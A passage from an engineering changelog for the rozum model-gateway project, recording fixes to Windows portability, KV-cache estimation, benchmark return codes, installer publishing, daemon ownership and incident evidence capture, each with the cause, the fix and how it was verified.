the decoded suffix with a `\u{FFFD}` trim and stops on `meta.eos.contains(&id)` — a set, which is
the multi-EOS half. Both engines drive it.

*Tool-history rendering* should not be lifted at all, and the entry's premise was wrong. The three
functions named `message_text` are three different jobs: `auto_context`'s flattens Text+ToolResult
with spaces for summarization; `mistralrs_backend`'s takes Text only, because tool calls go
structurally through `message_tool_calls`; the MLX one re-renders `ToolUse` into Qwen `<tool_call>`
markup plus image placeholders. Unifying them would either impose Qwen markup on mistralrs or strip
it from MLX. Same name, three subjects — the trap `spawn_support` already carries a note about.

*The KV/RAM preflight* was the real one, and it had already gone wrong quietly. `src/main.rs` held
its own KV-cache math beside `model_source::kv_bytes_per_position`, and **only the `main.rs` copy
read `layer_types`** — the explicit per-layer list that transformers is moving to. The shared copy
is the one the **residency gate** reserves on, so a config carrying the list without
`full_attention_interval` would have been counted as all-layers: for the shape of the model that
actually runs here that is a **4× over-estimate of the KV cache**, which does not crash anything —
it makes the gate refuse a load that fits and tell the operator the host is full when it is not.

One implementation now, `layer_types` first, and it also picked up the multi-head fallback
(`num_attention_heads` when a config states no KV heads) that only the other copy had. What is
deliberately NOT shared is the footprint around it: candle's ~5% scratch and MLX's cache+prefill
reserve (~5.5 GiB, smmr-D-calibrated) describe two different runtimes, and merging those would
refuse loads that fit — the mirror image of the bug above.

Three tests: the real Qwen3.5-4B shape carrying BOTH spellings, a list-only config (the case that
was wrong), and a list naming no full-attention layer at all — which falls through rather than
reporting a model with no KV.


## windows-fs-locks — one rule for where this user's files are, and the variable Windows does not set
Completed: 2026-08-14

The entry asked for two things and **neither existed any more.** Every advisory lock in the
workspace is already `std::fs::File::try_lock` — std, both platforms, no `fs2`/`fd-lock` — and the
code around them already carries Windows-aware comments; somebody ported that deliberately and the
board never heard. Path separators are already `PathBuf`: four `format!("{}/…")` hits in the two
crates holding room and cache paths, and not one is a filesystem path.

What was wrong is a line the entry does not mention. **`HOME` is not a Windows variable**, so every
path in the process fell to the same fallback there — and `PathBuf::from("/tmp")` on Windows names
`\tmp` on the current drive, a directory nobody created and every account shares. For a log file
that is untidy; for `share::gateway_dir()` it is not, because that holds the residency ledger whose
whole job is to stop a second model load from exhausting host RAM (BUG-003, a kernel-watchdog
reboot). A ledger two users share is not a ledger.

`crates/rozum-paths` — a leaf crate with no dependencies, the shape `rozum-stamp` set — now answers
`home_dir` / `state_dir` / `config_dir` / `temp_dir` for the six crates that had four copies of the
rule between them. `rozum-gateway` alone held three copies of the state directory, already differing
in shape, while a fourth in `rozum-meeting` resolved the same `rooms.json` the gateway console reads;
they agreed by coincidence. A crate rather than a module because `rozum-meeting` deliberately does
not depend on `rozum-core`, and a rule that cannot be shared gets copied.

Two paths deliberately did **not** move: `/tmp/rozum-agentic-*` (the bench writes those with
`mktemp -d /tmp/…`, so `temp_dir()` — macOS `$TMPDIR` — would make the archive step find nothing,
silently, every run) and `~/Library/LaunchAgents` (that path describes macOS, and hiding it behind a
portable name would hide which platform the function is for).

Unix behaviour is unchanged wherever `HOME` is set, and one test asserts exactly that for the
ledger. Spec: `docs/specs/windows-user-paths.md`.

## bench-rc-seeded-nondelivery — the three edit tasks could not tell "changed nothing" from "got it wrong"
Completed: 2026-08-14

`rc=11` and `rc=12` ask what is on disk, and for `fix`, `debug` and `multibug` the harness put a
manifest and a source file there before the agent started. So on exactly the tasks whose numbers the
boards quote for editing ability, an agent that wrote nothing scored `rc=10` — "delivered a complete
program and it is wrong".

`setup_task` now records `.rozum-seed` (sha256 of everything it seeded) and `rc=13` reports a workdir
that came back byte-identical: seeded files unchanged AND nothing added. The second half matters —
without it, leaving `src/lib.rs` alone and writing `src/main.rs` beside it reads as untouched.

The code states the measurement, not a culprit: a repair that edits and reverts ends byte-identical
too. The ignore-list can only suppress a `13`, never manufacture one, and a tampered manifest
degrades to "cannot say".

`setup_task` moved above the source guard so the test drives the real seeding path rather than a copy
that drifts. 46/46, and both halves proved able to fail — including the console check, whose first
version passed on one language and would have shipped a code the ru/uk consoles render as a bare
number. The archiver keeps `.rozum-seed`, so the verdict is re-checkable from an archived cell.

## windows-spawn-seams — the gateway's process control behind one seam, and the workspace compiles for Windows
Completed: 2026-08-14

`cargo check --workspace --no-default-features --target x86_64-pc-windows-gnu`: **0 errors**, from
26. Everything the gateway does to a child process — put it in its own group, ask if it is alive,
stop it, freeze a bench run, decide whether a file can be run at all, replace itself — was written
against `libc` at the call site in five files, and is now in `crates/rozum-gateway/src/procctl.rs`
with a unix and a Windows arm. `pid_alive` stopped being two implementations: `rozum-core::share`
already had both platforms, for reaping dead residency leases.

Three things this made me write down rather than paper over. **`Unsupported` is a third outcome**:
SIGSTOP has no supported Win32 equivalent, so the pause route answers with a reason instead of a
bare `false` that would send an operator hunting a bench run which was never asked to freeze — on
unix the body is byte-for-byte what the console has always parsed. **Ctrl+Break, never
`TerminateProcess`**: a hard kill of a process that may be mid-GPU-eval is what rebooted this Mac
once (BUG-001), and no caller here asked for a kill. And **one real unix change**: `group_alive(0)`
is now false — `kill(-0, 0)` addresses the caller's own process group, so a matrix record that was
never spawned used to read as alive and keep its stale live-state forever.

The board entry said the errors were in three files; there were five, plus two more in the
participant pool that only appeared once the library compiled. The count (26) was exact because it
came from the compiler; the file list was not because it came from memory. CI now runs
`cargo check --workspace --no-default-features` on `windows-latest` — the first time these packages
meet a real Windows box (MSVC, where the local proof was a GNU cross-check), so a red there is that
difference reporting itself rather than a regression.

**None of it has run on Windows.** The three claims most likely to be wrong are named in the spec,
along with the runtime gaps no compiler will catch: terminal sessions shell out to `tmux`, the
matrix to `bash`. Spec: `docs/specs/windows-spawn-seams.md`.

## bench-rc-partial-delivery — a manifest without source stopped being read as the model's fault
Completed: 2026-08-14

`rc=11` asked whether `Cargo.toml` exists, so a cell that wrote the manifest and lost the source
fell through to `rc=10` — the code every board entry reads as "the model wrote wrong code". Cargo has
no build target there, so there is no program to be wrong about. New `rc=12` for that shape,
including root-level `.rs` with no `src/`; `greet` stays exempt because it writes no files by design.
It matches a split `agentic_triage.py` already made (`missing_cargo_toml` vs `missing_src_rs`).

The rule became a function, `classify_rc`, because that is why the bug survived: four lines inside a
harness that needs a model, a gateway and ten minutes to reach them were never once executed.
`scripts/bench/test-classify-rc.sh` drives 15 workdir shapes plus each precedence pair in under a
second and is wired into CI — the first shell test in this repo to be.

All four readers agree: both summarizers bucket `partial` (apart from `deliver`; "wrote nothing" and
"wrote half" have different fixes) and the console gives 12 its own glyph in three languages instead
of ✗. The test asserts that agreement — 28/28, and 27/28 with exit 1 when a bucket is removed.

Deferred with it: the same misattribution one layer down, where file presence cannot answer it —
`bench-rc-seeded-tasks-cannot-report-non-delivery` in `BACKLOG.md`.


## bug030-pwa-rebuild — the meeting PWA builds from source again, and a failing build now says which kind of failure it is
Completed: 2026-08-14

BUG-030 closed. The upstream half landed as scalascript `2315f2ecf` — they rebased the branch,
reproduced the measurements and checked the type soundness themselves — and their shared toolchain
was restaged the same morning, so `install-bins.sh rozum-meeting-ssc` builds and publishes with no
override. The deployed binary is 1,708,320 bytes and :8405 is back on it.

The colours were the risk, not the compile: `hashStr` feeds the per-handle palette, so a different
`toInt` would silently recolour every transcript. Old binary on :8405 and new one on :8455, fetched
side by side — all eight routes byte-identical, and the live page after publishing identical to the
snapshot from the old binary minutes before.

Also removes the installer comment explaining why the build fails. Two versions of it were written,
both true when written and both false within a week, and the second cost a reader the assumption
that the toolchain was fine. `clients/meeting/build.sh` now diagnoses itself on failure — staged
toolchain digest vs its own tree — and says whether this is a restage, our source, or theirs.
Verified one real failure per branch.

## install-bins-clobbers-gateway — the installer published the CLI dispatcher over the engine
Completed: 2026-08-13

BUG-029. `scripts/install-bins.sh` installed the 56 MB `rozum-gateway`, then five minutes later
published the 634 KB `rozum` dispatcher over the same path, leaving a binary that execs itself at
the path six launchd jobs run — including the resident model. Fixed the name-pairing rule, bounded
both exec-checks, and made the published path prove itself before any service is restarted.

## matrix-task-info-single-source — one source for the bench task definitions, and a switch to serve the two public routes from .ssc
Completed: 2026-08-13

The console kept its own copy of the task prompts. Five of six had drifted from what the bench
actually sends, and `wordcount`/`multibug` were missing outright — 61 real cells answering `null`.
Both sides now read `scripts/bench/tasks.json`; a test asserts every task the bench can run has a
prompt and a difficulty. Resolved BUGS.md `matrix-task-info-is-a-stale-copy`.

Also lands `ROZUM_UCC_SSC_ORIGIN`, default OFF: when set, `/control/public/matrix/cell` and
`/view/{token}` are served by the .ssc program instead of in-process. Verified identical on all
1884 cells on disk in both positions, byte-for-byte through the proxy. An unreachable .ssc answers
502 rather than falling back, so the switch cannot pass a test while serving the old code.

## linux-rustls — the Linux build needed a system OpenSSL, and CI could not see it
Completed: 2026-08-10

Asked whether the workspace compiles on Linux, I checked rather than remembered, and `rozum-core` —
which knows nothing about the browser console — died in `openssl-sys`' build script before a line of
our code compiled. `reqwest`'s default TLS is `native-tls`: Security.framework on macOS, where it
costs nothing, and **OpenSSL** on Linux and Windows, where it is a system library that must be
found.

A different blocker from the webauthn one fixed the day before, one layer lower: `ucc` gating took
OpenSSL out of the console, this takes it out of everything else. Every crate here that makes HTTP
calls now asks for `rustls-tls` with `default-features = false` — the second half is what actually
drops native-tls — and names `charset` and `http2` explicitly, because they are in reqwest's default
set and losing HTTP/2 to a TLS change is a regression nobody would connect to its cause.

**CI did not catch it and would not have.** The Linux job passes because `ubuntu-latest` ships
OpenSSL; a hosted runner with the library preinstalled is not a container and is not a user's box.

Verified live rather than by graph alone: `models info` fetched HuggingFace metadata over HTTPS on
the new backend, `cargo tree -i openssl-sys` finds no such package in the Linux graph, and the macOS
suite is green. A Linux `cargo check` from this Mac now stops in `ring`, which compiles C for the
target with a cross toolchain this laptop does not have — that is the laptop, not the code, and CI
builds it natively on every push.

## ucc-optional — the console is a feature, not a fact of the binary
Completed: 2026-08-09
Spec: `docs/specs/ucc-optional.md`

`rozum-gateway` depended on `webauthn-rs` unconditionally, for the browser console's Face ID.
`webauthn-rs-core` depends on OpenSSL with no feature gate, so EVERY build of this binary needed a
native OpenSSL — and on Windows that is the difference between `cargo build` and an afternoon of
vcpkg. A machine that wants a model server had to build a passkey stack to get one.

The snapshot moved out first: `status.rs` — active gateway, residency ledger, installed catalog,
live agents and sessions — is pure reading and is what `gateway status --json` and `doctor` consume.
It had lived in `control.rs` since the console was written, which is the only reason it looked like
console code. `control` + `auth` are now behind `ucc` (default ON), and `control-serve` without the
feature exits with a sentence naming it rather than a silent no-op.

**Measured, not assumed:** with `--no-default-features`, `cargo tree -i openssl-sys` for the Windows
target finds nothing at all. The check then reaches the NEXT layer — 26 errors, all `std::os::unix`
in the process-spawn helpers — recorded as `windows-spawn-seams`, because removing one blocker is not
removing the platform's.

**And the answer to the other candidate, measured rather than guessed:** "webauthn on rustls" is not
a switch. `webauthn-rs-core 0.5.5` depends on `openssl` and `openssl-sys` unconditionally, with its
attestation and COSE verification built on them; replacing that is a fork of someone else's crate.
`openssl/vendored` remains the escape hatch for anyone who wants the console on Windows — now a
choice rather than a requirement.

## windows-daemon-ipc — the daemon's transport leaves unix (compiling, not running)
Completed: 2026-08-09
Spec: `docs/specs/windows-daemon-ipc.md`

`rozum-meeting` did not compile for Windows at all — 11 errors, every one a unix-domain socket. The
daemon's design was never the problem; the bytes' road was. `meeting::ipc` is now the whole platform
difference: unix socket as before, Windows named pipe, one `Stream`, one split, one shutdown signal,
one endpoint derivation so the daemon and its clients cannot disagree about where it is.

A named pipe rather than loopback TCP, deliberately: `127.0.0.1` is reachable by every account on the
machine, while a pipe and a unix socket both carry an ACL — and this endpoint speaks MCP as whoever
joined. The one real subtlety is that a named pipe has no listener object, so the server creates the
NEXT instance before serving the current one; a client connecting in between would otherwise find
nothing.

**Proven:** 11 Windows errors → 0 (and 0 for rozum-agent, rozum-meet, rozum-cli); the unix path
unchanged, the workspace suite green, and an isolated daemon opening and listing an incident over the
socket through the new seam. **Not proven:** anything about its behaviour on Windows. Nothing here
has run there, so the daemon prints that on startup and asks for a report, rather than letting the
first user read a defect as their own fault.

**A defect of my own, found by trying to verify this one.** The isolated e2e died: the previous day's
ownership rule ("where launchd's job exists, never spawn our own") applied to EVERY endpoint, so a
test with its own `XDG_RUNTIME_DIR` kickstarted the real job, waited for a socket in its temp
directory that could never appear, and then refused to start one. The rule was right about ownership
and wrong about scope — it now applies only to the machine's default endpoint, which is the one the
job actually serves.

The remaining Windows blocker is no longer this: `webauthn-rs` pulls `openssl-sys`, which needs a
Windows OpenSSL to build. Recorded as `windows-openssl-webauthn` with the three ways out.

## portability-cuda-gguf — the engine that ran on other people's hardware, except it did not
Completed: 2026-08-09
Spec: `docs/specs/gguf-portability.md`

`rozum-gguf` exists so rozum can run on machines that are not this Mac. Asked to bring it to a
working state on x86, I found three things in the way, and every one of them was found by trying to
run the engine rather than by reading it.

**`metal` was welded to the feature.** `llama-cpp-2` was declared `features = ["metal"]`, so
`--features gguf` asked for an Apple backend on Linux and Windows too. Metal now follows the TARGET,
and `gguf-cuda` / `gguf-vulkan` / `gguf-rocm` are their own features — which GPU exists is a property
of the machine, not of the request. Verified per target with `cargo tree --format {f}`: Metal on
darwin, absent on the x86 targets, and each GPU feature reaching llama-cpp-2.

**The admission gate refused every GGUF.** Footprint estimation only consulted the HF/MLX catalog, so
a `.gguf` path — which is how every GGUF is named — never matched, and a 138 MB model was refused
with "its size is UNKNOWN" on a host with 237 GB free. On an x86 box that is not an edge case, it is
the only case. The gate now measures the file with the same resolver the engine loads through, so
both open the same file; `--offline` had the same hole, and would tell an operator to download the
file they had just pointed at.

**The safety lever did not exist on the platform it protects.** Both RAM probes shelled out to
macOS-only tools. On Linux they returned nothing, so the gate that prevents an OOM reboot measured
NOTHING and failed open — on exactly the machines this engine is for. `/proc/meminfo` is read there
now, with the kB unit parsed rather than assumed: dropping it under-counts RAM by 1024×, which as a
budget means admitting everything. The parser has a test, because it is the part that can be checked
without a Linux box.

**Proven here:** the Mac build is unchanged, a 138 MB GGUF answered through the gateway's OpenAI
endpoint with `offloaded 0/31 layers to GPU` — the CPU path an x86 build takes — and rozum-core,
rozum-gguf, rozum-models and rozum-stamp compile for `x86_64-pc-windows-gnu` with zero errors.
**Not proven, and it needs hardware:** that CUDA/Vulkan/ROCm compile and run. The plumbing is right
and the code path is the one just exercised; "the features resolve" is not "it runs".

Also fixed on the way: a load failure surfaced as a bare "no backend found for <path>" because its
only report was a `tracing::warn` and nothing installs a subscriber.

## meeting-daemon-race — the fallback re-created what the fix removed
Completed: 2026-08-09

An hour after `meeting-daemon-ownership` shipped, `doctor` reported the same warn it was built to
clear. Cause, measured on the host: `install-bins.sh` restarted the job, a client called
`spawn_daemon` while launchd's copy was still binding, the ten-second wait expired, the fallback
fired, and the client's own daemon won the socket — two `meetings start --foreground` processes,
both parented to launchd, the unmanaged one serving.

The rule is now unconditional: **where the job exists, a client never spawns its own**, however the
kickstart went. A job that exists and cannot serve is a fault to report — `doctor --services` does —
not one to paper over by starting a daemon nothing can restart. The fallback remains exactly for the
case it was added for: a machine with no job at all. The wait is 30s, because a cold start while the
machine is publishing binaries and restarting five other jobs is slow rather than broken.

The rule sits in one two-line function with a test, since the defect WAS the condition: "the
kickstart did not answer in time" had been allowed to mean "so make one of our own".

## plugin-services — one declaration instead of four copies
Completed: 2026-08-09

Taken in the narrow form the operator approved, after measuring what "plugin-ization" actually
contained: two of its four entries are hardware-gated (nothing to place while one model runs on one
Mac), one rewrites the matrix-critical request/SSE path for no payoff on a frozen model, and one —
this — removes a list that existed in four places.

Those four: `doctor`'s table of labels and probes, the launchd plists, `install-bins.sh`'s map of
which binary belongs at which path, and `service.rs`'s label constant. Every one of them was edited
separately during 2026-08-08..09 — the drift row, the restart-after-publish fix, the meeting-daemon
ownership change — which is how three copies that must agree become two that do not.

`src/services.rs` now declares each service once. `doctor` reads it, `rozum-gateway services --json`
prints it for scripts, `install-bins.sh` asks it instead of hardcoding pairs, and `service.rs` takes
the gateway label from it.

**Intent and obedience stay separate.** `install-bins.sh` still derives destination PATHS from the
installed plists, because the roster is what launchd actually executes. Keeping both is what lets
them be compared, and two comparisons are now findings: a `com.rozum.*` job nothing declares, and a
declared service whose plist runs a different binary — the mismatch that once published the 54 MB
engine over the 627 KB dispatcher because the name was guessed.

**What was deliberately not done:** how services START. That machinery has sharp edges — the same
day, replacing a binary killed a live service and a handoff nearly signalled the wrong pid — and the
payoff of this entry is maintenance, not capability. Refactoring the start path would have added risk
to a change that buys none.

Verified where it could bite: the new path list from `install-bins.sh` is byte-identical to the old
one for all five binaries, and the two new checks have tests, because on this machine they are both
correctly silent.

## meeting-daemon-ownership — the job with KeepAlive owned nothing
Completed: 2026-08-09
Spec: `docs/specs/meeting-daemon-ownership.md`

Every client — the Telegram bridge, the MCP proxy, a bare CLI call — started its own detached daemon
when it found none, and whoever won the `flock` beside the socket then served `:8401` and the MCP
socket for everyone. It worked, which is why it lasted a week as a `warn` nobody could clear: the
service ran while the guarantee behind it did not. `com.rozum.meeting-daemon` — the copy with
`KeepAlive`, the one thing that brings the service back at 4am — sat loaded and owning nothing.

**The decision: where launchd's job exists, launchd owns the daemon; where it does not, whoever needs
it starts it.** `spawn_daemon` asks first — `launchctl kickstart` (without `-k`: a running job must
not be restarted because a client wanted to talk to it) and wait for the socket — and falls back to
its own copy only where no job is installed, because "works anywhere with no install" is the property
that made this usable and trading it away swaps one failure for another.

**The handoff is a command, not a repair.** `rozum meetings handoff` stops the unmanaged daemon
gracefully and kickstarts the job; `--dry-run` says what it would do. A working service is stopped
for a second or two, and choosing when that happens is an operator's call — `doctor --services` now
names the command instead of performing it, because a check that fixes things is a check nobody can
trust to only look.

**The defect its own test surfaced:** the first version stopped the pid in `meetings.pid`. On this
machine that happened to BE the socket owner, so every check passed — but the pidfile is written by
whoever started last, so on the next machine it would have signalled launchd's idle copy and left the
unmanaged daemon serving: a handoff reporting success and changing nothing. It signals the pid that
holds the socket now.

Live: `svc:meeting-daemon` went from a week-old `warn` to `running (pid 26050) and owns the socket`,
the machine reads **6 ok, 0 warn, 0 fail**, and a second run says "nothing to do".

The environment half turned out to be already fixed and was re-checked rather than assumed: a
client-spawned daemon carries no `ROZUM_WEB_SECRET`, and since BUG-024 the secret is read from
`~/.rozum/secrets/web-secret` when the variable is absent, making `:8401` a property of the
installation rather than of who won the socket.

## doctor-drift-noise — the fact always, the colour only when it means something
Completed: 2026-08-09

Hours after the drift check landed, the machine read "1 ok, 5 warn": master had moved seven commits
during one working session and every service was correctly, uselessly yellow. The spec for that
check says a red that is usually red gets ignored. I wrote that sentence and then shipped the shape
it forbids.

The distance now always appears in the row's text; the VERDICT waits for staleness that means
something — a deployed build a day old or more, or one whose age cannot be determined at all
(unstamped, or a commit this checkout does not know). A day because that is the recorded failure: a
feature "shipped" for a day while the daemon serving it had never heard of it. Being a few commits
behind mid-session is not that. The age is read from the stamped sha with `git show -s --format=%ct`
— the sha already knows when it was written.

Live after the change: rows read "10 commits behind origin/master (f12dbcc), built 42m ago" and stay
`ok`; the only warn left on the machine is the pre-existing socket-ownership one.

## mtg-incident-repro — what may leave a working tree, and on whose authority
Completed: 2026-08-09
Spec: `docs/specs/incident-repro.md`

The evidence an incident already carried — transcript, gateway log slice, machine snapshot — is
rozum's data about itself. This is the first step that copies SOMEONE ELSE'S files into a store with
a wider readership: a room is read by the support console, through busi SSO, and by whoever is in the
Telegram bridge. So the questions got answered on purpose instead of by accident.

**Inputs, not a copy of the tree.** The commit, the branch, the TRACKED diff (staged and unstaged),
the failing command, and environment variables named one by one. `git diff HEAD` is the mechanism
precisely because it cannot see an untracked or ignored file — which is where `.env`, tokens and
dumps live. What was left behind is stated, so a bundle cannot read as a clean tree.

**A secret REFUSES the capture.** Not scrubbed, not partially posted. `meeting redact` hides content
at read time and the bytes stay in the room's log on disk, so a redacted secret is a leaked secret
with a curtain in front of it; the only safe moment to stop is before the write. The scan is a
heuristic and every run says so — a clean scan is not a clean bill of health, and only the reporter
knows what is in their diff. Placeholders (`<your_key>`, `changeme`, `$VAR`, short values) do not
trip it, because a guard that fires constantly is a guard that gets disabled.

**Manual, never automatic** (the operator's decision): a program that copies a user's files into a
shared room whenever something breaks is not the same as rozum describing itself.

Verified live end to end, not by exit code: an untracked `.env` holding a bot token stayed out and
was reported as not captured; the same token in a TRACKED file refused the capture and nothing
reached the thread; a clean capture landed as an event message beside the machine snapshot. One test
caught the token-shape scanner anchoring at the start of the line, which missed the exact shape this
project has leaked before — `TELEGRAM="8412345678:AAH…"`.

## doctor-deployment-drift — healthy and three days old was one verdict
Completed: 2026-08-08
Spec: `docs/specs/deployment-drift.md`

`doctor --services` could call every service healthy and be right while the binary serving it was
days behind `master` — three times in two days, once leaving a feature "shipped" for a day while the
daemon had never heard of it. Health and freshness are different questions; only the first was ever
asked.

Binaries now carry the commit they were built from, in a dependency-free `rozum-stamp` crate, and
the check reads the FILE — a binary that cannot start is the case most worth reporting, and asking
the resident-model gateway its version would cost a model load. Distance is counted against
`origin/master`, because a stale clone comparing to its own `HEAD` pronounces itself current.
Unstamped binaries are warned about rather than skipped: their age is unknown, and reporting unknown
as silence is exactly the substitution being removed. Foreign binaries that can never carry a stamp
(`rozum-meeting-ssc`) stay silent.

**Four defects in my own mechanism, each found one step later than the last, which is the useful
part of this entry:**

1. `#[used]` on a `&str` — the compiler kept the static, the linker dropped it. Caught by its test.
2. The scanner contains the string it scans for, so the first match was the `MARK_PREFIX` constant
   and a stamped binary read as unstamped. Caught by its test.
3. A `&str` static is a POINTER: `#[used]`/`no_mangle` keep the pointer while the bytes sit in a
   section `-dead_strip` removes. Passed in DEBUG, vanished in RELEASE — a green suite while an
   unstamped binary went to the operator's machine. The text is the static now, and the real gate
   moved to the artifact: `install-bins.sh` refuses to publish a workspace binary with no stamp,
   because a property that only holds in the profile nobody ships is not a property.
4. The sha scan had no upper bound, and the linker had put `axum::rejection` right after the stamp —
   a leading `a` is a hex digit, so it read a 41-character "commit" that git denied, and the check
   reported a binary built from HEAD as built from nowhere. `rozum-meet` was silent through the same
   bug because what followed ITS stamp was not hex; my own probe used a `{7,40}` regex and so could
   not reproduce what the code did.

Proven live in both directions: freshly deployed rows silent, `svc:mcp-http` reporting itself one
commit behind while its binary lagged. `install-bins.sh` also stopped asking periodic jobs to hold a
pid — the first deploy called `com.rozum.doctor` unsettled while it was healthy, a false red on the
one job that exists to not cry wolf.

## shared-checkout-guard — closed by verifying, not by building
Completed: 2026-08-08

The entry asked for a pre-commit hook because "nothing enforces" the worktree-first rule. The hook
had landed the same day (`f0c6dd2`), and the entry had already outlived its subject — the exact rot
this backlog was triaged for a day earlier.

So the work was to check rather than to write: `scripts/githooks/test-pre-commit.sh` passes 9/9, and
a real `src/doctor.rs` edit staged in the shared checkout is refused live, with the worktree command
in the message. It is installed repo-level (`core.hooksPath`), which is what makes it apply inside
worktrees too, and `AGENTS.md` names the one command a fresh clone needs.

Recorded because "read the code before believing the board" is now the third entry this week whose
remaining work was zero.

## meeting-ssc-unbuildable — a live service that could not be rebuilt, for two import lines
Completed: 2026-08-08

`~/.local/bin/rozum-meeting-ssc` had served the phone meeting web on :8405 since 2026-06-29 as the
ONLY artifact of itself: the source stopped building inside the standard library, so the one thing
that could not happen was a fix if it broke.

The cause turned out to be far smaller than "the Rust backend has no List lowering". Measured one
import at a time in an otherwise empty program: `std/http.ssc` → 19 lowering errors, `std/fs.ssc` →
1, `std/process.ssc` → 0, `std/ui/primitives.ssc` → 0. The same names used UNIMPORTED resolve to
intrinsics and lower straight to the emitted runtime. Deleting two import lines took this file from
20 errors to 0. Then `ProcessOptions(None, Map(), None)` still refused to compile at all 23 call
sites — default parameters are a declared capability the backend does not apply — so the fourth
argument is spelled out. A header comment says all of this, because the imports look like an
oversight and the next person to tidy them up would put the service back in its box.

Verified by DIFF, not by exit code: a comparison build on :8406 alongside the live :8405 returned
byte-identical pages except one link, `8447→8448`, which comes from `16ec79a` and is what
`deploy-ucc-web.sh` has printed since — the live binary was stale, which was the point.

**Publishing it then took the service down, and that is the more useful half of this entry.**
`mv` is atomic for the filesystem, not free for the process running from that path: macOS kills a
running process whose executable is replaced and calls it `OS_REASON_CODESIGNING`, which reads like
a signature problem and is not. launchd's throttle held the port dark for about a minute while
`install-bins.sh` reported success. Publishing a binary a job execs IS restarting that job, so it
now does it deliberately and waits — and the first version of that wait accepted a pid, printed
"back (pid 6507)" while the old process still held the port, and watched the real service arrive as
pid 6644. It waits for a pid that survives three seconds now, and exits non-zero if none does.

## ucc-ssc-backend (measurement slice) — where a .ssc UCC server gets its data
Completed: 2026-08-08
Spec: `docs/specs/ucc-ssc-data-seam.md`

The sibling's `ucc-ssc-backend.md` measured what GATES a route and named the session question as
the critical path. This slice measured the second axis it left open: where a route's DATA lives.

26 GET routes classified by hand — the grep pass was wrong and counted `share::now_unix`, a clock,
as in-process state. The finding is that almost nothing in the console is truly in-process: rozum's
state is file-backed by construction. That is the trap, not the relief — reading it from a second
language means duplicating a private format and its locking discipline, and the residency ledger is
a directory of reservation entries with lifetime-lock sidecars reaped under an admit lock, where a
reader that skips the discipline sees dead reservations as live. **One format, one reader.**

The portable boundary already exists in rozum and nobody planned it: the messenger console serves
nine routes by shelling out to a CLI that prints JSON. **`/control/status` served from .ssc,
demonstrated** — a program whose whole body execs `rozum gateway status --json` was emitted through
`emit-rust`, built, and answered the operator's live machine state (10 keys, real model, 1
resident). The richest read route in the console, from ScalaScript, ledger still single-reader.

I got one thing wrong first and corrected it in the spec: I called `--json` the missing blocker
after running `rozum status --json`, which is not the subcommand, and drew a conclusion from the
error message.

Two toolkit findings on the way, reported upstream (`scalascript@aa2deb83e`): **importing** a std
module is what breaks Rust lowering, not using its functions — `std/http.ssc` 19 errors,
`std/fs.ssc` 1, `std/process.ssc` 0, and the same names unimported are intrinsics that lower fine.
That is why the live `:8405` meeting server cannot be rebuilt: two import lines. And
`ProcessOptions(None, Map(), None)` emits a struct literal missing the defaulted field.

## mtg-incident-context — the part of an incident that is not in the room
Completed: 2026-08-08
Spec: `docs/specs/incident-evidence.md`

Read the code before believing the backlog again: `thread_context` already gathered everything the
ROOM knows — the thread record, every message in it, participants, timespan, operator-linked
messages, and the auto-gathered lead-up. That was most of this entry, and it shipped with the
threads work.

What it could not answer is the question a responder actually opens an incident with: **what was the
machine doing at the time?** Answering it meant leaving the room for `launchctl`, a probe, and
`~/.rozum-gateway.log` — every one of those a step in each of the five incidents recorded in August.

**The log slice** comes from the incident's own timespan, and starts five minutes BEFORE it was
filed: an incident is always reported after its symptom, so a window opening at `created_ts` begins
just after the thing being looked for — a fresh incident carried a one-second slice until this. It
is capped at 200 lines and says `matched` next to `shown`, because a slice that truncates silently
is a slice that misleads. Sliceable at all only because the gateway now dates its start lines
(`service-liveness`); before that a log with 1203 starts and no clock could not be cut by time.

**The machine snapshot** is taken when the incident is OPENED, because logs are history and can be
sliced later, while the state of the machine cannot: by the time anyone reads the incident, the
services have restarted and the binaries have been replaced. It is written as an `event` MESSAGE, so
it belongs to the thread by construction, `repair-threads` rebuilds it with everything else, and
every surface that shows a timeline already shows it. The room lock is dropped before it runs and it
runs under a 20s budget — a probe is slowest exactly when the machine is sick, which is when
incidents get opened. A snapshot that fails says what failed instead of being skipped: a missing
snapshot and a healthy machine look identical in an empty bundle.

`rozum meetings incident show` prints the slice's tail with the counts, so the shell twin sees what
the console and the agents see. Workdir/repro capture was NOT built — it needs a policy about what
may be copied out of a working tree; recorded as `mtg-incident-repro` rather than half-done.

## mtg-resolving — the metric that grew while nothing happened
Completed: 2026-08-08
Spec: `docs/specs/incident-resolving.md`

Took the backlog's biggest strategic item and read the code first. The incident state machine,
escalation with an assignee and a note, and resolution records were all already built and tested —
the entry had aged past its own subject. Three things were genuinely missing, and one of them was
not missing but wrong:

**Time-to-resolve was measured to `updated_ts`**, which moves on any later change: a message, a pin,
an owner. The same incident reported **4 minutes** or **24.7 hours** depending on whether somebody
commented the next morning — measured, by running the test against the old code. A number that grows
while nothing happens is worse than no number, because it gets read as a trend. Threads record when
they REACHED a terminal state, and the metric uses that.

**Reopen is now a fact** (`reopened`), and reopening clears the resolution time — the work restarted,
so the clock does. The eventual duration is still measured from the original creation: an incident
that took three tries took as long as it took.

**Escalation rate**, because `by_state` only ever counted what is escalated right now — a thread
escalated and then resolved left no trace in it.

The rebuild-from-log path (`repair-threads`) reconstructs all three, since the log is where the
transitions are recorded.

## gateway-log-clock — a rate instead of a counter
Completed: 2026-08-08

`~/.rozum-gateway.log` held 1203 starts and `launchctl` reported `runs = 3152`, with nothing to say
whether that accumulated over a month or over an afternoon. Restart RATE is exactly the signal that
separates a healthy service from BUG-013 (four days of crash-looping that took the assistant down)
and BUG-025 (a respawn every ~9 s while every surface stayed green) — and both were found by
somebody happening to read a counter, which is not a mechanism.

The gateway prints one dated line per start, and `doctor --services` counts them: `restarted 2× in
the last hour`, appended only when there is something to say — a note on every healthy line is a
note people stop reading. A log with no dated start reads as "not instrumented", never as "zero
restarts", because a zero there would look like health.

Verified on the machine: two kickstarts 27 s apart, both dated in the log, and the check reported
the pair.

## doctor-confirm — the watcher's first finding was about the watcher
Completed: 2026-08-08

Installed in the morning, by evening it had posted seven `svc:meeting-ssc` failures into the room.
The service was fine: every one landed while the host was compiling, and direct probes answered 200
in milliseconds before and after. A small single-threaded server missing a 3 s probe under load is
not an outage — and a watcher that calls it one is the cry-wolf this whole check exists to remove.

Two changes: the probe waits 10 s, and a change is posted only after the same disagreement has been
seen on two consecutive ticks. Recovery is confirmed the same way, so a single good tick cannot
un-say a failure either.

Exercising it found a third thing: the first run had been treating "no state yet" as a
disagreement, so the SECOND tick would have announced the entire roster at once. A baseline records
what is and says nothing.

